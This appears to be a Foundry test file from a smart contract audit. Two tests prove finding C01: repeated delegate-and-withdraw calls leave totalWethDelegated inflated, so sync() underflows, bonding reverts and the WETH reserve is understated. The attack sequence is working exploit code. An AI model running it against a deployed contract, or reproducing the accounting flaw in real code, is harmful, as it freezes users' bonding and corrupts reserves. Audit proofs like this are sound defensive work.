// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.19;
import "./BaseC.sol";

contract C01_DelegateWithdraw is BaseC {
  /// Anyone can add WETH as a delegate and withdraw it at once. withdraw() never lowers
  /// totalWethDelegated, so sync() subtracts WETH that is no longer there; once the phantom
  /// total exceeds core's WETH balance, sync() underflows, and with reLP on every bond reverts.
  function test_C01_withdrawLeavesTotalWethDelegated_bricksSyncAndBond() public {
    core.setIsreLP(true);
    _bond(user, 1 ether); // baseline: bonding with reLP on works

    weth.mint(attacker, 5 ether);
    vm.startPrank(attacker, attacker);
    weth.approve(address(core), type(uint256).max);
    for (uint256 i; i < 4; i++) {
      uint256 id = core.addToDelegate(5 ether, 10e8);
      core.withdraw(id);
    }
    vm.stopPrank();
    assertEq(weth.balanceOf(attacker), 5 ether, "attacker got all WETH back");
    assertEq(core.totalWethDelegated(), 20 ether, "phantom delegated WETH");
    assertGt(20 ether, weth.balanceOf(address(core)), "phantom exceeds core WETH");

    vm.expectRevert();
    core.sync();

    vm.prank(user, user);
    vm.expectRevert();
    core.bond(1 ether, 0, user);
  }

  function test_C01_withdrawUnderstatesWethReserve() public {
    uint256 coreWeth = weth.balanceOf(address(core));
    weth.mint(attacker, 4 ether);
    vm.startPrank(attacker, attacker);
    weth.approve(address(core), type(uint256).max);
    uint256 id = core.addToDelegate(4 ether, 10e8);
    core.withdraw(id);
    vm.stopPrank();
    core.sync();
    assertEq(weth.balanceOf(address(core)), coreWeth);
    assertEq(_wethReserve(), coreWeth - 4 ether, "reserve understated by withdrawn delegate WETH");
  }
}
